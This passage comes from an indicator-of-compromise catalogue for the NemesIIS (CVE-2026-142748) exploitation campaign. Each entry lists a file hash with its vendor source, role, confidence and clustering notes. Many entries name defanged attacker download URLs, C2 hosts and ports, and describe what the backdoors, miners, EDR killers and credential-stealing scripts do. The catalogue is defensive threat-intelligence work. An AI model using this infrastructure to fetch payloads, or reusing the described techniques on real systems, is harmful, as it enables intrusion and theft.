- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: miner; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `winhost.exe` from hxxp://130.12.182[.]25:8080/winhost.exe; a later row calls a `winhost.exe` from the same URL "Monero miner related".

### `ba135902eab767b17147f7b6352febb81ea40b624b1e7d89d82a86cb29a89f25`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Datadog IOC table (vantage not stated): "Polygon EtherHiding C2 implant", observed as `msedge.exe` and `fontdrvhost.exe`; one of three implant hashes Datadog lists (that these three are the versions behind the swapped download URL is our reading: Datadog does not map them to the swaps, and "swapped three times" could mean four versions). Datadog says the exploit command downloads a backdoor named `msedge.exe` and saves it as `C:\windows\Temp\svchost.exe`, that in 48 hours the attacker swapped the binary behind the download URL three times (each version with fewer VirusTotal detections than the last), and that the backdoor reads its C2 domain from a Polygon smart contract through a legitimate API (EtherHiding).

### `bc732ce1f66a627dc1f8c65e31e5bb032986694938a312171de3a1594af3246c`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `c172cb49d6d903249d222772f912abe5b8f0334d402eb0a7f8011ad4c949a7fe`

type: sha256 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: ransom_note; first-hand, confidence high; Unit 42 IOC table (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): SHA-256 of the `README.md` ransom note, which contains the qTox contact ID.; first seen 2026-12-12

### `c41c842d9797efa7f26197b5c878f4eaad740f32ec482c0822578a3b8f36c112`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Datadog IOC table (vantage not stated): "Polygon EtherHiding C2 implant", observed as `msedge.exe`, `svchost.exe` and `iis2shell.exe`; one of three implant hashes Datadog lists (that these three are the versions behind the swapped download URL is our reading: Datadog does not map them to the swaps, and "swapped three times" could mean four versions). Datadog says the exploit command downloads a backdoor named `msedge.exe` and saves it as `C:\windows\Temp\svchost.exe`, that in 48 hours the attacker swapped the binary behind the download URL three times (each version with fewer VirusTotal detections than the last), and that the backdoor reads its C2 domain from a Polygon smart contract through a legitimate API (EtherHiding).

### `c8ff89247e47bae1f5d2859503bca405d198eedd9b766cef9a022e73e73a4048`

type: sha256 · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: payload; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): SHA-256 of `beacon_src.cs`, the C# reverse beacon sent as source and compiled on the victim with the .NET compiler Windows ships; it connects to 91.213.189[.]7:9443, announces `NMSRV12|`, polls every 12 seconds and ends output with `<<END>>`.; VARIANT: `222941cb…` (Lupovis, the second version of `beacon_src.cs`)

### `cbbead3b9a7ca5f38ef307b5d42a08cf5344b64f0a149d629b33a9be7fb484a1`

type: sha256

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: tool; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `gs-netcat_x86_64-cygwin_full.zip` from the public hackerschoice gsocket GitHub repository. A public tool: a match means the tool, not NemesIIS.

### `d2fcf28897ddc2137141d838b734664ff7592e03fcd467a433a51cb4976b4fb1`

type: sha256 · clusters: [C-13](clusters/C-13-wx-hta-miner.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: miner; first-hand, confidence medium; Acronis IOC table: "wx.exe (XMRig)", the miner of the wx operator, active from 11:20 UTC on 2026-12-10 (Acronis clustering confidence: high; ours: medium), saved as `C:\ProgramData\b\wx.exe`. A build of the public XMRig miner: a match means this miner build, not necessarily this operator (our note).

### `df15eebcccfcbc6898bf59a61e46dd3098db33cd06da2ff234457cbb9ddc59b5`

type: sha256 · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: payload; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): SHA-256 of `SvcTelemetry.dll`, a DLL beacon built on the operator's server with a cross compiler, meant to be downloaded to `C:\Windows\Temp\`, registered under `AppInit_DLLs` and to call back on port 9001. Lupovis did not analyse it and saw nothing showing it load or call back.

### `e6c868b117119c29beb7d369093f8ee9690efacba12a8f666cdc139ca757ef9c`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `f004643fe2538eae4051661e0a567498d46c81c934bf0e0a8ea2ed454e39cc41`

type: sha256 · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; first-hand, confidence high; Field Effect (sample analysis): `nw.exe`, a 64-bit Rust program whose hash matches the TDGate remote access trojan sample published by Blackpoint Cyber; its configuration names TDGate C2 888317[.]xyz on port 443, td-pool-01[.]f1push-eino[.]workers[.]dev, a WebSocket tunnel path and the pool gulf[.]moneroocean[.]stream:443. Field Effect has not seen it run on monitored servers.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress IOC CSV (vantage not stated): a file named `nw.exe`; the report says script `x` downloads `nw.exe` from hxxp://149.104.111[.]71/nw.exe.

### `f0b037e52231c4e83a0eedac7662ff5dd968239dd24732b560eaecc45f0cc4bd`

type: sha256 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: loader; first-hand, confidence high; Huntress (sample analysis): SHA-256 of `project.xml`, the MSBuild inline-task loader that decrypts and loads the encryptor in memory.; first seen 2026-12-12

### `f35d2a1468370ecc8700cca8f11d5dfd5390bed98c7cd4b0b8373f6aef3cfee2`

type: sha256

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence medium; Datadog IOC table (vantage not stated): "Metasploit Mettle/Meterpreter ELF (C2 `:8445`, host context)", listed as "Host downloaded ELF", a Linux file downloaded from 196.251.102[.]210 (our reading); the C2 port is given without its host. A payload of the public Metasploit framework.

### `f55da5a1644f748d0fe6b7ee101a81df3f6c061a6e45d887a31f0a33b3b2cb79`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `f7ad94dd80c54168eb486024dd143143543c0e930e4d6789d37b49c3d4088579`

type: sha256 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence high; Acronis IOC table (sample analysis): "avkiller_2d.zip / a.zip (side-load package as recovered)", holding `zoom.exe`, `WINMM.dll` and `config_oegzvp.tmp`; its entries are dated December 9, 2:40 PM (zip timestamps carry no time zone). Sophos lists a SHA-1 of `avkiller_2d.zip` (`543be03d…`); the hash types differ, so the two cannot be compared.
- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays Blackpoint Cyber (IOC table): SHA-256 of `avkiller_2d.zip`, the Variant E security-tool killer archive.

### `f83560719a0054cb9911811372d0fcb2d8b3704d30c5503cd0aeeccda3dc6b4b`

type: sha256 · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence low; Acronis IOC table (sandbox detonation and victim telemetry): "dropped driver (BYOVD candidate)", one of three randomly named drivers the WinWatchdog EDR killer drops into the temp folder; the sandbox flagged the drivers as known vulnerable drivers that attackers load to act from the kernel. Our reading: a vulnerable driver is signed vendor software, so a match shows the driver, not WinWatchdog (C-10), and a block could break the vendor's software; so generic: part of C-10, left untagged.

## sha1

### `0b497049a8dc5d129c32c807e41e98413fcf0f37`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `install_user.ps1` from hxxp://64.120.92[.]37/py2bd/install_user.ps1; it downloads and installs `c2py-v5.22.zip` (`fd9d2cff…`) from the same host and `c2py38-v2.8.zip` (`6c1e473a…`) from a trycloudflare[.]com host.

### `184c24db0ae29cc0411c4e69675a94f40c16c224`

type: sha1 · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium)

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: loader; first-hand, confidence high; Rapid7 (sample analysis): hash of `Wmdrb`, the obfuscated PowerShell loader fetched from hxxp://38.33.137[.]165:30858/Wmdrb, which runs a shellcode runner that injects the C-09 Cobalt Strike beacon.

### `18aae133bbda359c33b9287d953c5cac0d9d15ea`

type: sha1 · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): file `s` from hxxp://180.71.194[.]241:5999/s, the C-06 payload server; the CSV lists two hashes for this URL. Huntress says `/s` on port 4999 served the miner batch script `f`.

### `1c285413dce8f9838b1210303bf9b79e7b19a2ff`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `install-1.bat` from hxxp://182.255.88[.]100/install-1.bat.

### `1da69057c417995bc3f3a924a62573755c60d79d`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `nj8ao4.ps1` from hxxps://files[.]catbox[.]moe/nj8ao4.ps1, which references hxxps://169.254.169[.]254/metadata (our reading: a cloud-credential lookup).

### `20177aa4f5930aa93c274d507c14cb7eea3f68ed`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `extract64.exe` from hxxps://ultimatesoft[.]net/extract64.exe, also seen as `wsslogon.exe`; the CSV lists three hashes for this URL.

### `2890493ca9311eb0245cc0843fcb9538913933c1`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `rs_32efff721d97.exe` from hxxp://84.32.70[.]155:23457/rs_32efff721d97.exe. The CSV types this hash as `url`.

### `2bbd56d0a1c88833c208ede121c687b9a1b76692`

type: sha1 · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): file `s` from hxxp://180.71.194[.]241:5999/s, the C-06 payload server; the CSV lists two hashes for this URL. Huntress says `/s` on port 4999 served the miner batch script `f`.

### `2dcf95bc02e3078e30da9494d7effde22b0ff777`

type: sha1 · clusters: [C-15](clusters/C-15-1ps1-python-loader.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `1.ps1` from hxxp://45.86.68[.]64/1.ps1. Huntress lists SHA-256 `802d0178…` for `1.ps1` from the same host; the hash types differ, so the two cannot be compared.

### `2ea8a01bad1fca56325171e4761d7d1a693345fc`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `opayload-forged-windows-amd64.exe`, from hxxps://wispy-glade-2b61[.]leovo9304[.]workers[.]dev/dl/w3pt3.exe.

### `2fdcba80b8e47eaf551ced8f4f689f0b0953c787`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: webshell; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `w.aspx` from hxxp://70.34.206[.]199:8000/w.aspx. Our reading: a web shell (not stated).

### `43b17c7e1c6eef3389c587cc5ef9ac64c0ee68a8`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `nemesiis.exe` from hxxps://neme[.]excellentboy[.]xyz/nemesiis.exe, also seen as `cookie_exporter.exe`.

### `44de0cf8e71c10516105d2a59494b000c0db1fbe`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `dlllhost.exe` from hxxps://cloud[.]hello-guitar[.]com/apps/richdocumentscode/dlllhost.exe.

### `4695bf3ad37a082ea70bb67dbd6cd13fccb7d00a`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `install-agent.ps1` from 38.55.133[.]238:32002/api/installer/download (URL truncated in the note).

### `4ca0df84026a98d1b6dd9cd33d95a956d5a6da2b`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): labelled only `m15.dll`. Huntress's machineKey stealer (C-03) is an 8 KB DLL of that name, but Huntress publishes no hash, and a file name alone is not an overlap under our cluster rules, so it is unclustered.

### `4f4ee9a85b6500f446cf36619c7c604fd6453e83`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: miner; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `winhost.exe` from hxxp://130.12.182[.]25:8080/winhost.exe, "Monero miner related".

### `51dac89e5fbfa2e3bca3a955ee6c40485bc287d5`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): file `u` from hxxp://140.235.39[.]236/u; the CSV lists three different hashes for this URL.

### `5220c679727d40d2d6a16609d7842a58e5523d4c`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): batch file in the Pastebin paste `FvX4YQcs` (hxxps://pastebin[.]com/raw/FvX4YQcs).

### `5240a187b1ec3fe486ce8e63d455ea631e449558`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: webshell; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `nx.aspx`, "related to" the GitHub account Nxploited. Our reading: a web shell from a public exploit repository, so a match may mean the public tool, not one actor.

### `53529c98f4595715c94dd62ec929f52e22de9679`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `d.bin` from hxxp://64.83.17[.]253:8000/t1/d.bin, decoded by `l.ps1`; the decrypted PowerShell (SHA-1 `ed719020…`) embeds a JSON configuration whose `url` is hxxp://64.83.17[.]253:8080/updates/check, with token, key, UUID and interval fields (values not given).

### `543be03d27962f8b8cd57ec5693ffeeb226e62ad`

type: sha1 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: tool; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `avkiller_2d.zip` from hxxps://179.43.175[.]22[.]nip[.]io/dl/avkiller_2d.zip, the security-tool killer archive of Field Effect's Variant E (one server).

### `5865b21160553cad959941fae83669f283d8ba9d`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `up.bin` from hxxp://103.142.212[.]35/up.bin (also seen as `Privcalc.dll`); the CSV lists two different hashes for this file name and URL.

### `5abb22bac1acbcfc106038bb3319c70c6b101b4c`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `l.ps1` from hxxp://64.83.17[.]253:8000/t1/l.ps1, which decodes `d.bin`.

### `5e12b91d81913f0e1df57035429eaa48faf9aa57`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `wd.ps1` from hxxps://167-114-187-145[.]sslip[.]io/wd.ps1, which downloads and runs a "suspicious" `kb.exe`, sets up registry persistence and configures WebSocket C2 connections.

### `65265c8ab2ce937e5d1045c71c209b0a906c9fde`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `up.bin` from hxxp://103.142.212[.]35/up.bin (also seen as `Privcalc.dll`); the CSV lists two different hashes for this file name and URL.

### `66b415d0a4a8b7143b32ce403dd164d9b4e743d3`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `extract64.exe` from hxxps://ultimatesoft[.]net/extract64.exe, also seen as `wsslogon.exe`; the CSV lists three hashes for this URL.

### `6c1e473a323260ff52a70ce823693a19738408f8`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `c2py38-v2.8.zip`, downloaded and installed by `install_user.ps1` through a trycloudflare[.]com tunnel.

### `71c77b7186620ac2c5402aa92495027b33ea3652`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `x.ps1` from hxxp://130.94.109[.]54/x.ps1, which references hxxp://130.94.109[.]54/i.ps1.

### `73604c6d530d54b4f509cc99608ec12337713c71`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: tool; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "Reverse Socks Proxy" downloaded from 84.32.70[.]155:23457/rs_pool_000.exe. Our note: Sophos's payload list names `ATK/RevSocks-D`, consistent with an open-source proxy; a match may mean the public tool.

### `7552f7aa6d6522c9da82a27ca9f445738f0613e6`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `7d7f94ffc8.ps1` from hxxp://167.172.148[.]209:80/7d7f94ffc8.ps1.

### `7793a2475ea88959385b48bc7d2d08ed0c43b4b2`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): ASP file in the Pastebin paste `h1NE2ku9`. Our reading: probably a web shell (not stated).

### `795fd9a07331c16eb6425d759c50321f07f41510`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `0zkly4.ps1` from hxxps://files[.]catbox[.]moe/0zkly4.ps1.

### `79ecd4a9b6296c87a193077fee5cace2e12580a3`

type: sha1 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "Related to v8agent.exe" (the payload of Field Effect's Variant E (one server)); the relation is not explained.

### `8458f875669146f41ed8d00a8d30f97f594a2b4f`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: webshell; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `nx.aspx` from hxxp://64.83.17[.]253:8000/nx.aspx. Our reading: a web shell (the name matches the `nx.aspx` files Sophos relates to the GitHub account Nxploited).

### `84f0075499cdbc3915f5248acbca1204b00718d0`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): file `u` from hxxp://140.235.39[.]236/u; the CSV lists three different hashes for this URL.

### `8a8ae6bc3f275b911fc7b361103a30e7ec00f981`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `sv1.dat` from hxxp://95.179.136[.]140:8080/sv1.dat.

### `92b80d5eb8673c1ab955cfba45735b78de4691b6`

type: sha1 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "Related to v8agent.exe" (the payload of Field Effect's Variant E (one server)); the relation is not explained.

### `93b2fbc10a13f1ae7f7d2a7fca187e70ccf5724d`

type: sha1 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: encryptor; first-hand, confidence high; Huntress (sample analysis): SHA-1 of the decrypted encryptor DLL `FileEncryptor20.dll`.; first seen 2026-12-12

### `9693fdfa10e98cdb7347df753ebcecf8d4cb6fb7`

type: sha1 · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `nc.ps1` from hxxps://relay[.]coral-86[.]eu[.]org/nc.ps1 and hxxps://nemesis-relay[.]coral-86-2[.]workers[.]dev/nc.ps1. Sophos: explicit NemesIIS references in its description, credential harvesting across cloud and Windows environments, exfiltration through dedicated relay endpoints, targeting AWS IAM role and ECS credentials.

### `9a9ed387dae9d84ce651ffa65c00f0bbef1c8e05`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): file `u` from hxxp://140.235.39[.]236/u; the CSV lists three different hashes for this URL.

### `9cfbe827428cfa0d5fc9ba59ef298f6d3623b70e`

type: sha1 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "Related to v8agent.exe" (the payload of Field Effect's Variant E (one server)); the relation is not explained.

### `9f958b7bc46e3f8cbf64a56523d261524f4f1d6e`

type: sha1 · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: payload; relayed, confidence medium; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): SHA-1 of `iis.exe` (Field Effect spells it in upper case).

### `9fda2b3d3e3ed0abef8bbc223997fffac7dbc9e7`

type: sha1

